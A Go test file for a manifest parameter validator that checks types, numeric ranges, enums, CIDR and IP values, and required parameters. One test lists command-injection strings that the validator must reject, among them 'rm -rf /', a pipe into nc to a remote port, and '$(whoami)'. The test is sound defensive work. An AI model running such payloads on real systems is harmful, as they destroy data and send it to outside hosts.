package manifest

import (
	"errors"
	"testing"
)

func floatPtr(v float64) *float64 {
	return &v
}

func TestValidateParameters_ValidInputs(t *testing.T) {
	schema := map[string]ParameterSpec{
		"target_host": {
			Type:     "string",
			Required: true,
			Min:      floatPtr(3),
			Max:      floatPtr(50),
			Regex:    `^[a-zA-Z0-9.-]+$`,
		},
		"port": {
			Type:     "integer",
			Required: true,
			Min:      floatPtr(1),
			Max:      floatPtr(65535),
			Default:  5099,
		},
		"verbose": {
			Type:    "boolean",
			Default: false,
		},
		"mode": {
			Type:          "enum",
			AllowedValues: []string{"stealth", "aggressive", "audit"},
			Default:       "audit",
		},
		"subnet": {
			Type:     "cidr",
			Required: true,
		},
		"gateway": {
			Type:     "ip",
			Required: true,
		},
	}

	inputs := map[string]any{
		"target_host": "database.internal.corp",
		"port":        5099,
		"verbose":     true,
		"mode":        "audit",
		"subnet":      "192.168.1.0/24",
		"gateway":     "192.168.1.1",
	}

	err := ValidateParameters(schema, inputs)
	if err != nil {
		t.Fatalf("expected valid parameters to pass, got: %v", err)
	}
}

func TestValidateParameters_CommandInjectionPrevention(t *testing.T) {
	schema := map[string]ParameterSpec{
		"path": {
			Type:     "string",
			Required: true,
		},
	}

	dangerousInputs := []string{
		"/var/log; rm -rf /",
		"/tmp | nc 1.1.1.1 4444",
		"$(whoami)",
		"`id`",
		"test & disown",
		"path\nmalicious",
		"test<script",
	}

	for _, payload := range dangerousInputs {
		inputs := map[string]any{"path": payload}
		err := ValidateParameters(schema, inputs)
		if err == nil {
			t.Fatalf("expected command injection rejection for '%s', got nil", payload)
		}
		if !errors.Is(err, ErrCommandInjectionRisk) {
			t.Fatalf("expected ErrCommandInjectionRisk for '%s', got: %v", payload, err)
		}
	}
}

func TestValidateParameters_IntegerConstraints(t *testing.T) {
	schema := map[string]ParameterSpec{
		"count": {
			Type: "integer",
			Min:  floatPtr(5),
			Max:  floatPtr(100),
		},
	}

	// Below min
	if err := ValidateParameters(schema, map[string]any{"count": 4}); !errors.Is(err, ErrConstraintViolation) {
		t.Errorf("expected ErrConstraintViolation for below min, got: %v", err)
	}

	// Above max
	if err := ValidateParameters(schema, map[string]any{"count": 101}); !errors.Is(err, ErrConstraintViolation) {
		t.Errorf("expected ErrConstraintViolation for above max, got: %v", err)
	}

	// Float with fraction passed to integer
	if err := ValidateParameters(schema, map[string]any{"count": 12.34}); !errors.Is(err, ErrInvalidParameterType) {
		t.Errorf("expected ErrInvalidParameterType for float fraction, got: %v", err)
	}

	// Valid integer
	if err := ValidateParameters(schema, map[string]any{"count": 50}); err != nil {
		t.Errorf("expected valid integer to pass, got: %v", err)
	}
}

func TestValidateParameters_EnumConstraints(t *testing.T) {
	schema := map[string]ParameterSpec{
		"action": {
			Type:          "enum",
			AllowedValues: []string{"read", "write", "verify"},
		},
	}

	// Valid enum
	if err := ValidateParameters(schema, map[string]any{"action": "verify"}); err != nil {
		t.Errorf("expected valid enum to pass, got: %v", err)
	}

	// Disallowed value
	if err := ValidateParameters(schema, map[string]any{"action": "delete"}); !errors.Is(err, ErrConstraintViolation) {
		t.Errorf("expected ErrConstraintViolation for invalid enum, got: %v", err)
	}
}

func TestValidateParameters_CIDRAndIP(t *testing.T) {
	schema := map[string]ParameterSpec{
		"net_cidr": {Type: "cidr"},
		"host_ip":  {Type: "ip"},
	}

	// Valid CIDR and IP
	if err := ValidateParameters(schema, map[string]any{
		"net_cidr": "10.0.0.0/8",
		"host_ip":  "127.0.0.1",
	}); err != nil {
		t.Errorf("expected valid CIDR and IP to pass, got: %v", err)
	}

	// Invalid CIDR
	if err := ValidateParameters(schema, map[string]any{
		"net_cidr": "999.999.0.0/99",
		"host_ip":  "127.0.0.1",
	}); !errors.Is(err, ErrConstraintViolation) {
		t.Errorf("expected ErrConstraintViolation for bad CIDR, got: %v", err)
	}

	// Invalid IP
	if err := ValidateParameters(schema, map[string]any{
		"net_cidr": "10.0.0.0/8",
		"host_ip":  "not-an-ip",
	}); !errors.Is(err, ErrConstraintViolation) {
		t.Errorf("expected ErrConstraintViolation for bad IP, got: %v", err)
	}
}

func TestValidateParameters_RequiredAndDefaults(t *testing.T) {
	schema := map[string]ParameterSpec{
		"mandatory": {
			Type:     "string",
			Required: true,
		},
		"optional_with_default": {
			Type:    "integer",
			Default: 42,
		},
	}

	// Missing required parameter
	if err := ValidateParameters(schema, map[string]any{}); !errors.Is(err, ErrMissingRequiredParam) {
		t.Errorf("expected ErrMissingRequiredParam, got: %v", err)
	}

	// Satisfied required parameter
	if err := ValidateParameters(schema, map[string]any{"mandatory": "supplied"}); err != nil {
		t.Errorf("expected success with default fallback, got: %v", err)
	}
}
